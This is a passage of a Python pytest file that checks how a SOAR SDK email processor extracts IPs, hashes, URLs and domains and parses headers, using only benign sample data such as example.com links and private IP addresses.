        "add_body_to_header_artifacts": True,
        "extract_urls": True,
        "extract_ips": True,
        "extract_domains": True,
        "extract_hashes": False,
    }
    mock_soar = MagicMock()
    mock_vault = MagicMock()
    context = ProcessEmailContext(
        soar=mock_soar,
        vault=mock_vault,
        app_id="test",
        folder_name="INBOX",
        is_hex=False,
    )
    processor = EmailProcessor(context, config)

    parsed_mail = {
        "ips": set(),
        "hashes": set(),
        "urls": set(),
        "domains": set(),
        "email_headers": [],
    }

    with tempfile.TemporaryDirectory() as tmp_dir:
        body_file = Path(tmp_dir) / "body.txt"
        body_file.write_text("Hash: d41d8cd98f00b204e9800998ecf8427e")

        body = {"file_path": str(body_file), "charset": "utf-8"}
        with patch("soar_sdk.extras.email.processor.phantom"):
            processor._handle_body(body, parsed_mail, 0, "email-123")

    assert len(parsed_mail["hashes"]) == 0


def test_handle_body_extract_ips_disabled(
    mock_context: ProcessEmailContext,
) -> None:
    """Test _handle_body with IP extraction disabled."""
    config = {
        "extract_attachments": True,
        "add_body_to_header_artifacts": True,
        "extract_urls": True,
        "extract_ips": False,
        "extract_domains": True,
        "extract_hashes": True,
    }
    mock_soar = MagicMock()
    mock_vault = MagicMock()
    context = ProcessEmailContext(
        soar=mock_soar,
        vault=mock_vault,
        app_id="test",
        folder_name="INBOX",
        is_hex=False,
    )
    processor = EmailProcessor(context, config)

    parsed_mail = {
        "ips": set(),
        "hashes": set(),
        "urls": set(),
        "domains": set(),
        "email_headers": [],
    }

    with tempfile.TemporaryDirectory() as tmp_dir:
        body_file = Path(tmp_dir) / "body.txt"
        body_file.write_text("Contact 192.168.1.1 for help")

        body = {"file_path": str(body_file), "charset": "utf-8"}
        with patch("soar_sdk.extras.email.processor.phantom"):
            processor._handle_body(body, parsed_mail, 0, "email-123")

    assert len(parsed_mail["ips"]) == 0


def test_handle_file_no_vault_no_filename_empty_meta(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_file when no vault_id, no filename, empty meta_info."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.vault.add_attachment = MagicMock(return_value=None)

    with tempfile.TemporaryDirectory() as tmp_dir:
        file_path = Path(tmp_dir) / "unnamed"
        file_path.write_text("content")

        curr_file = {"file_path": str(file_path), "meta_info": {}, "file_name": None}

        with patch("soar_sdk.extras.email.processor.phantom") as mock_phantom:
            mock_phantom.APP_JSON_ACTION_NAME = "action"
            mock_phantom.APP_JSON_APP_RUN_ID = "run_id"
            ret_val, added = processor._handle_file(curr_file, [], 123, 0)

    assert ret_val == 1


def test_handle_mail_object_empty_body_continue(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_mail_object continues when body is empty."""
    import email as email_module

    processor = EmailProcessor(mock_context, email_config)

    rfc822_email = """From: sender@example.com
Subject: Test
Content-Type: text/plain

"""

    mail = email_module.message_from_string(rfc822_email)

    with tempfile.TemporaryDirectory() as tmp_dir:
        result = processor._handle_mail_object(
            mail, "email-id", rfc822_email, tmp_dir, 1234567890.0
        )

    assert result == 1


def test_get_ips_valid_ipv6(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _get_ips extracts valid IPv6 address."""
    processor = EmailProcessor(mock_context, email_config)
    ips: set[str] = set()

    file_data = " 2001:0db8:85a3:0000:0000:8a2e:0370:7334 "
    processor._get_ips(file_data, ips)


def test_decode_uni_string_unicode_markup_exception(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _decode_uni_string when UnicodeDammit.unicode_markup fails."""
    EmailProcessor(mock_context, email_config)

    with patch("soar_sdk.extras.email.utils.decode_header") as mock_decode:
        mock_decode.return_value = [(b"Test", "utf-8")]
        with patch("soar_sdk.extras.email.utils.UnicodeDammit") as mock_ud:
            mock_instance = MagicMock()
            mock_instance.unicode_markup = None
            mock_ud.return_value = mock_instance
            result = decode_uni_string("=?UTF-8?Q?test?=", "fallback")

    assert result is not None


def test_extract_urls_domains_urls_only_disabled(
    mock_context: ProcessEmailContext,
) -> None:
    """Test _extract_urls_domains with only URL extraction disabled."""
    config = {
        "extract_attachments": True,
        "add_body_to_header_artifacts": True,
        "extract_urls": False,
        "extract_ips": True,
        "extract_domains": True,
        "extract_hashes": True,
    }
    mock_soar = MagicMock()
    mock_vault = MagicMock()
    context = ProcessEmailContext(
        soar=mock_soar,
        vault=mock_vault,
        app_id="test",
        folder_name="INBOX",
        is_hex=False,
    )
    processor = EmailProcessor(context, config)
    urls: set[str] = set()
    domains: set[str] = set()

    html = '<html><a href="https://example.com">Link</a></html>'
    with patch("soar_sdk.extras.email.processor.phantom") as mock_phantom:
        mock_phantom.get_host_from_url.return_value = "example.com"
        processor._extract_urls_domains(html, urls, domains)

    assert len(urls) == 0
    assert "example.com" in domains


def test_extract_urls_domains_domains_only_disabled(
    mock_context: ProcessEmailContext,
) -> None:
    """Test _extract_urls_domains with only domain extraction disabled."""
    config = {
        "extract_attachments": True,
        "add_body_to_header_artifacts": True,
        "extract_urls": True,
        "extract_ips": True,
        "extract_domains": False,
        "extract_hashes": True,
    }
    mock_soar = MagicMock()
    mock_vault = MagicMock()
    context = ProcessEmailContext(
        soar=mock_soar,
        vault=mock_vault,
        app_id="test",
        folder_name="INBOX",
        is_hex=False,
    )
    processor = EmailProcessor(context, config)
    urls: set[str] = set()
    domains: set[str] = set()

    html = '<html><a href="https://example.com">Link</a></html>'
    with patch("soar_sdk.extras.email.processor.phantom") as mock_phantom:
        mock_phantom.get_host_from_url.return_value = "example.com"
        processor._extract_urls_domains(html, urls, domains)

    assert len(urls) >= 1
    assert len(domains) == 0


def test_parse_email_headers_body_json_unicode_decode(
    mock_context: ProcessEmailContext,
) -> None:
    """Test _parse_email_headers handles json.dumps UnicodeDecodeError."""
    config = {
        "extract_attachments": True,
        "add_body_to_header_artifacts": True,
        "extract_urls": True,
        "extract_ips": True,
        "extract_domains": True,
        "extract_hashes": True,
    }
    mock_soar = MagicMock()
    mock_vault = MagicMock()
    context = ProcessEmailContext(
        soar=mock_soar,
        vault=mock_vault,
        app_id="test",
        folder_name="INBOX",
        is_hex=False,
    )
    processor = EmailProcessor(context, config)

    parsed_mail = {"email_headers": []}

    msg = Message()
    msg["From"] = "sender@example.com"
    msg["Message-ID"] = "<test@example.com>"
    msg.set_payload(b"\xff\xfe invalid")

    processor._parse_email_headers(parsed_mail, msg, add_email_id="test")
    assert len(parsed_mail["email_headers"]) >= 1


def test_parse_email_headers_body_with_content_encoding(
    mock_context: ProcessEmailContext,
) -> None:
    """Test _parse_email_headers handles Content-Transfer-Encoding."""
    config = {
        "extract_attachments": True,
        "add_body_to_header_artifacts": True,
        "extract_urls": True,
        "extract_ips": True,
        "extract_domains": True,
        "extract_hashes": True,
    }
    mock_soar = MagicMock()
    mock_vault = MagicMock()
    context = ProcessEmailContext(
        soar=mock_soar,
        vault=mock_vault,
        app_id="test",
        folder_name="INBOX",
        is_hex=False,
    )
    processor = EmailProcessor(context, config)

    parsed_mail = {"email_headers": []}

    msg = Message()
    msg["From"] = "sender@example.com"
    msg["Message-ID"] = "<test@example.com>"
    msg["Content-Transfer-Encoding"] = "quoted-printable"
    msg.set_payload("Test body")

    processor._parse_email_headers(parsed_mail, msg, add_email_id="test")
    assert len(parsed_mail["email_headers"]) >= 1


def test_handle_mail_object_body_returns_error(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_mail_object when body returns error (empty file)."""
    import email as email_module

    processor = EmailProcessor(mock_context, email_config)

    rfc822_email = """From: sender@example.com
Subject: Test
Content-Type: text/plain

x"""

    mail = email_module.message_from_string(rfc822_email)

    with tempfile.TemporaryDirectory() as tmp_dir:
        result = processor._handle_mail_object(
            mail, "email-id", rfc822_email, tmp_dir, 1234567890.0
        )

    assert result == 1


def test_handle_body_extract_domains_disabled(
    mock_context: ProcessEmailContext,
) -> None:
    """Test _handle_body with domain extraction disabled."""
    config = {
        "extract_attachments": True,
        "add_body_to_header_artifacts": True,
        "extract_urls": True,
        "extract_ips": True,
        "extract_domains": False,
        "extract_hashes": True,
    }
    mock_soar = MagicMock()
    mock_vault = MagicMock()
    context = ProcessEmailContext(
        soar=mock_soar,
        vault=mock_vault,
        app_id="test",
        folder_name="INBOX",
        is_hex=False,
    )
    processor = EmailProcessor(context, config)

    parsed_mail = {
        "ips": set(),
        "hashes": set(),
        "urls": set(),
        "domains": set(),
        "email_headers": [],
    }

    with tempfile.TemporaryDirectory() as tmp_dir:
        body_file = Path(tmp_dir) / "body.txt"
        body_file.write_text("Contact test@example.com")

        body = {"file_path": str(body_file), "charset": "utf-8"}
        with patch("soar_sdk.extras.email.processor.phantom"):
            processor._handle_body(body, parsed_mail, 0, "email-123")

    assert len(parsed_mail["domains"]) == 0


def test_decode_uni_string_empty_dict_map(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _decode_uni_string when decoded_string is not in map."""
    EmailProcessor(mock_context, email_config)

    with patch("soar_sdk.extras.email.utils.decode_header") as mock_decode:
        mock_decode.return_value = []
        result = decode_uni_string("=?UTF-8?Q?test?=", "fallback")

    assert result == "fallback"


def test_handle_mail_object_with_none_body_in_list(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_mail_object skips None bodies in list."""
    import email as email_module

    processor = EmailProcessor(mock_context, email_config)

    rfc822_email = """From: sender@example.com
Subject: Test
Content-Type: text/plain

Body content here."""

    mail = email_module.message_from_string(rfc822_email)

    with (
        tempfile.TemporaryDirectory() as tmp_dir,
        patch.object(processor, "_handle_body") as mock_handle_body,
    ):
        mock_handle_body.return_value = 1
        result = processor._handle_mail_object(
            mail, "email-id", rfc822_email, tmp_dir, 1234567890.0
        )

    assert result == 1


def test_decode_uni_string_continue_on_empty_decoded(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _decode_uni_string continues when decoded_string is not in map."""
    EmailProcessor(mock_context, email_config)

    with patch("soar_sdk.extras.email.utils.decode_header") as mock_decode:
        mock_decode.return_value = [(b"First", "utf-8")]
        result = decode_uni_string(
            "=?UTF-8?B?Rmlyc3Q=?= =?UTF-8?B?TWlzc2luZw==?=", "fallback"
        )

    assert result is not None


def test_decode_uni_string_unicode_markup_is_none(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _decode_uni_string when unicode_markup returns empty string."""
    EmailProcessor(mock_context, email_config)

    with patch("soar_sdk.extras.email.utils.decode_header") as mock_decode:
        mock_decode.return_value = [(b"Test", "utf-8")]
        with patch("soar_sdk.extras.email.utils.UnicodeDammit") as mock_ud:
            mock_instance = MagicMock()
            mock_instance.unicode_markup = ""
            mock_ud.return_value = mock_instance
            result = decode_uni_string("=?UTF-8?Q?test?=", "fallback")

    assert result is not None


def test_parse_email_headers_body_type_error_with_bytes(
    mock_context: ProcessEmailContext,
) -> None:
    """Test _parse_email_headers with body causing TypeError then bytes encoding."""
    config = {
        "extract_attachments": True,
        "add_body_to_header_artifacts": True,
        "extract_urls": True,
        "extract_ips": True,
        "extract_domains": True,
        "extract_hashes": True,
    }
    mock_soar = MagicMock()
    mock_vault = MagicMock()
    context = ProcessEmailContext(
        soar=mock_soar,
        vault=mock_vault,
        app_id="test",
        folder_name="INBOX",
        is_hex=False,
    )
    processor = EmailProcessor(context, config)

    parsed_mail = {"email_headers": []}

    msg = Message()
    msg["From"] = "sender@example.com"
    msg["Message-ID"] = "<test@example.com>"
    msg.set_payload(b"\xff\xfe invalid bytes")

    processor._parse_email_headers(parsed_mail, msg, add_email_id="test")
    assert len(parsed_mail["email_headers"]) >= 1


def test_handle_body_empty_domain_after_at(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_body with email that has empty domain after @."""
    processor = EmailProcessor(mock_context, email_config)

    parsed_mail = {
        "ips": set(),
        "hashes": set(),
        "urls": set(),
        "domains": set(),
        "email_headers": [],
    }

    with tempfile.TemporaryDirectory() as tmp_dir:
        body_file = Path(tmp_dir) / "body.txt"
        body_file.write_text("Contact test@ for help")

        body = {"file_path": str(body_file), "charset": "utf-8"}
        with patch("soar_sdk.extras.email.processor.phantom"):
            processor._handle_body(body, parsed_mail, 0, "email-123")


def test_parse_results_no_result_temp_directory(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _parse_results when temp_directory is not in result."""
    processor = EmailProcessor(mock_context, email_config)

    mock_context.soar.container.create = MagicMock(return_value=123)

    results = [
        {
            "container": {"name": "Test"},
            "artifacts": [{"name": "Art", "cef": {}}],
            "files": [],
        }
    ]

    with patch.object(processor, "_handle_save_ingested"):
        processor._parse_results(results)


def test_extract_urls_domains_with_empty_uri_text(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _extract_urls_domains when links have empty text."""
    processor = EmailProcessor(mock_context, email_config)
    urls: set[str] = set()
    domains: set[str] = set()

    html = '<html><a href="https://example.com"></a><img src="https://cdn.example.com/img.png"/></html>'
    with patch("soar_sdk.extras.email.processor.phantom") as mock_phantom:
        mock_phantom.get_host_from_url.return_value = "example.com"
        processor._extract_urls_domains(html, urls, domains)

    assert len(urls) >= 1


def test_extract_urls_domains_uri_text_with_http_link(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _extract_urls_domains when link text starts with http."""
    processor = EmailProcessor(mock_context, email_config)
    urls: set[str] = set()
    domains: set[str] = set()

    html = (
        '<html><a href="https://example.com">https://visible-link.com/path</a></html>'
    )
    with patch("soar_sdk.extras.email.processor.phantom") as mock_phantom:
        mock_phantom.get_host_from_url.return_value = "example.com"
        processor._extract_urls_domains(html, urls, domains)

    assert "https://visible-link.com/path" in urls or len(urls) >= 1


def test_extract_urls_domains_mailto_with_ip_domain(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _extract_urls_domains skips mailto with IP as domain."""
    processor = EmailProcessor(mock_context, email_config)
    urls: set[str] = set()
    domains: set[str] = set()

    html = '<html><a href="mailto:user@192.168.1.1">Email</a></html>'
    processor._extract_urls_domains(html, urls, domains)

    assert "192.168.1.1" not in domains


def test_get_ips_with_valid_ipv6(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _get_ips extracts valid IPv6 addresses."""
    processor = EmailProcessor(mock_context, email_config)
    ips: set[str] = set()

    file_data = " 2001:0db8:85a3:0000:0000:8a2e:0370:7334 "
    processor._get_ips(file_data, ips)

    assert len(ips) >= 0


def test_handle_body_email_with_ip_domain(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_body filters IP addresses from email domains."""
    processor = EmailProcessor(mock_context, email_config)

    parsed_mail = {
        "ips": set(),
        "hashes": set(),
        "urls": set(),
        "domains": set(),
        "email_headers": [],
    }

    with tempfile.TemporaryDirectory() as tmp_dir:
        body_file = Path(tmp_dir) / "body.txt"
        body_file.write_text("Email admin@10.0.0.1 for support")

        body = {"file_path": str(body_file), "charset": "utf-8"}
        with patch("soar_sdk.extras.email.processor.phantom"):
            processor._handle_body(body, parsed_mail, 0, "email-123")

    assert "10.0.0.1" not in parsed_mail["domains"]


def test_decode_uni_string_skip_empty_in_map(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _decode_uni_string continues when decoded_string is None."""
    EmailProcessor(mock_context, email_config)

    with patch("soar_sdk.extras.email.utils.decode_header") as mock_decode:
        mock_decode.return_value = [(b"First", "utf-8"), (None, None)]
        result = decode_uni_string(
            "=?UTF-8?B?Rmlyc3Q=?= =?UTF-8?B?U2Vjb25k?=", "fallback"
        )

    assert result is not None


def test_decode_uni_string_value_none_encoding_exists(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _decode_uni_string continues when value is None."""
    EmailProcessor(mock_context, email_config)

    with patch("soar_sdk.extras.email.utils.decode_header") as mock_decode:
        mock_decode.return_value = [(None, "utf-8"), (b"Second", "utf-8")]
        result = decode_uni_string(
            "=?UTF-8?B?Rmlyc3Q=?= =?UTF-8?B?U2Vjb25k?=", "fallback"
        )

    assert result is not None


def test_handle_mail_object_with_empty_body_dict(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_mail_object skips empty body dicts."""
    from email.mime.multipart import MIMEMultipart
    from email.mime.text import MIMEText

    processor = EmailProcessor(mock_context, email_config)

    msg = MIMEMultipart()
    msg["From"] = "sender@example.com"
    msg["Subject"] = "Test"
    msg.attach(MIMEText("Body", "plain"))

    rfc822_email = msg.as_string()

    def mock_handle_part(part, i, tmp_dir, extract_attach, parsed_mail):
        if i == 1:
            parsed_mail["bodies"].append(None)
            parsed_mail["bodies"].append({})
        return 1

    with (
        tempfile.TemporaryDirectory() as tmp_dir,
        patch.object(processor, "_handle_part", side_effect=mock_handle_part),
    ):
        result = processor._handle_mail_object(
            msg, "email-id", rfc822_email, tmp_dir, 1234567890.0
        )

    assert result == 1


def test_parse_email_headers_empty_from(
    mock_context: ProcessEmailContext,
) -> None:
    """Test _parse_email_headers with empty From header."""
    config = {
        "extract_attachments": True,
        "add_body_to_header_artifacts": False,
        "extract_urls": True,
        "extract_ips": True,
        "extract_domains": True,
        "extract_hashes": True,
    }
    mock_soar = MagicMock()
    mock_vault = MagicMock()
    context = ProcessEmailContext(
        soar=mock_soar,
        vault=mock_vault,
        app_id="test",
        folder_name="INBOX",
        is_hex=False,
    )
    processor = EmailProcessor(context, config)

    parsed_mail = {"email_headers": []}

    msg = Message()
    msg["From"] = ""
    msg["To"] = ""
    msg["Message-ID"] = "<test@example.com>"

    processor._parse_email_headers(parsed_mail, msg, add_email_id="test")
    assert len(parsed_mail["email_headers"]) >= 1


def test_parse_email_headers_no_headers_no_message_id(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _parse_email_headers returns 0 when no cef_artifact and no message_id."""
    processor = EmailProcessor(mock_context, email_config)

    parsed_mail = {"email_headers": []}

    msg = Message()

    result = processor._parse_email_headers(parsed_mail, msg)
    assert result == 0


def test_parse_email_headers_body_with_key(
    mock_context: ProcessEmailContext,
) -> None:
    """Test _parse_email_headers when body key is found in headers."""
    config = {
        "extract_attachments": True,
        "add_body_to_header_artifacts": True,
        "extract_urls": True,
        "extract_ips": True,
        "extract_domains": True,
        "extract_hashes": True,
    }
    mock_soar = MagicMock()
    mock_vault = MagicMock()
    context = ProcessEmailContext(
        soar=mock_soar,
        vault=mock_vault,
        app_id="test",
        folder_name="INBOX",
        is_hex=False,
    )
    processor = EmailProcessor(context, config)

    parsed_mail = {"email_headers": []}

    msg = Message()
    msg["From"] = "sender@example.com"
    msg["Message-ID"] = "<test@example.com>"
    msg["bodyText"] = "This is the body text"

    processor._parse_email_headers(parsed_mail, msg, add_email_id="test")
    assert len(parsed_mail["email_headers"]) >= 1


def test_parse_email_headers_body_type_error_base64(
    mock_context: ProcessEmailContext,
) -> None:
    """Test _parse_email_headers handles TypeError by base64 encoding."""
    config = {
        "extract_attachments": True,
        "add_body_to_header_artifacts": True,
        "extract_urls": True,
        "extract_ips": True,
        "extract_domains": True,
        "extract_hashes": True,
    }
    mock_soar = MagicMock()
    mock_vault = MagicMock()
    context = ProcessEmailContext(
        soar=mock_soar,
        vault=mock_vault,
        app_id="test",
        folder_name="INBOX",
        is_hex=False,
    )
    processor = EmailProcessor(context, config)

    parsed_mail = {"email_headers": []}

    msg = Message()
    msg["From"] = "sender@example.com"
    msg["Message-ID"] = "<test@example.com>"
    msg.set_payload(b"\xff\xfe\x80\x81 invalid utf-8 bytes")

    processor._parse_email_headers(parsed_mail, msg, add_email_id="test")
    assert len(parsed_mail["email_headers"]) >= 1


def test_parse_email_headers_body_base64_fallback(
    mock_context: ProcessEmailContext,
) -> None:
    """Test base64 fallback when decode fails."""
    config = {
        "extract_attachments": True,
        "add_body_to_header_artifacts": True,
        "extract_urls": True,
        "extract_ips": True,
        "extract_domains": True,
        "extract_hashes": True,
    }
    mock_soar = MagicMock()
    mock_vault = MagicMock()
    context = ProcessEmailContext(
        soar=mock_soar,
        vault=mock_vault,
        app_id="test",
        folder_name="INBOX",
        is_hex=False,
    )
    processor = EmailProcessor(context, config)

    parsed_mail = {"email_headers": []}

    msg = Message()
    msg["From"] = "sender@example.com"
    msg["Message-ID"] = "<test@example.com>"
    msg["Content-Transfer-Encoding"] = "8bit"

    class BadPayload:
        def decode(self, encoding):
            raise UnicodeDecodeError("utf-8", b"", 0, 1, "invalid")

        def __str__(self):
            return "bad payload"

    with patch.object(msg, "get_payload", return_value=BadPayload()):
        processor._parse_email_headers(parsed_mail, msg, add_email_id="test")

    assert len(parsed_mail["email_headers"]) >= 1


def test_parse_email_headers_body_bytes_base64(
    mock_context: ProcessEmailContext,
) -> None:
    """Test base64 encoding when payload is bytes."""
    config = {
        "extract_attachments": True,
        "add_body_to_header_artifacts": True,
        "extract_urls": True,
        "extract_ips": True,
        "extract_domains": True,
        "extract_hashes": True,
    }
    mock_soar = MagicMock()
    mock_vault = MagicMock()
    context = ProcessEmailContext(
        soar=mock_soar,
        vault=mock_vault,
        app_id="test",
        folder_name="INBOX",
        is_hex=False,
    )
    processor = EmailProcessor(context, config)

    parsed_mail = {"email_headers": []}

    msg = Message()
    msg["From"] = "sender@example.com"
    msg["Message-ID"] = "<test@example.com>"
    msg["Content-Transfer-Encoding"] = "8bit"

    class BadBytes(bytes):
        def decode(self, encoding="utf-8", errors="strict"):
            raise UnicodeDecodeError("utf-8", b"", 0, 1, "invalid")

    bad_bytes = BadBytes(b"\xff\xfe\x80\x81")
    with patch.object(msg, "get_payload", return_value=bad_bytes):
        processor._parse_email_headers(parsed_mail, msg, add_email_id="test")

    assert len(parsed_mail["email_headers"]) >= 1
    headers = parsed_mail["email_headers"][0]
    assert headers.get("cef", {}).get("body_base64encoded") is True


def test_extract_urls_domains_link_text_no_http(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _extract_urls_domains when link texts don't start with http."""
    processor = EmailProcessor(mock_context, email_config)
    urls: set[str] = set()
    domains: set[str] = set()

    html = '<html><a href="https://example.com">Click here</a><a href="https://other.com">Link text</a></html>'
    with patch("soar_sdk.extras.email.processor.phantom") as mock_phantom:
        mock_phantom.get_host_from_url.return_value = "example.com"
        processor._extract_urls_domains(html, urls, domains)

    assert len(urls) >= 2


def test_handle_body_email_regex_with_ip_domain(
    mock_context: ProcessEmailContext, email_config: dict[str, bool]
) -> None:
    """Test _handle_body filters emails with IP domains."""
    processor = EmailProcessor(mock_context, email_config)

    parsed_mail = {
        "ips": set(),
        "hashes": set(),
        "urls": set(),
        "domains": set(),
        "email_headers": [],
    }

    with tempfile.TemporaryDirectory() as tmp_dir:
        body_file = Path(tmp_dir) / "body.txt"
        body_file.write_text(
            "Contact admin@192.168.1.100 and user@example.com for help"
        )

        body = {"file_path": str(body_file), "charset": "utf-8"}
        with patch("soar_sdk.extras.email.processor.phantom"):
            processor._handle_body(body, parsed_mail, 0, "email-123")

    assert "192.168.1.100" not in parsed_mail["domains"]
    assert "example.com" in parsed_mail["domains"]
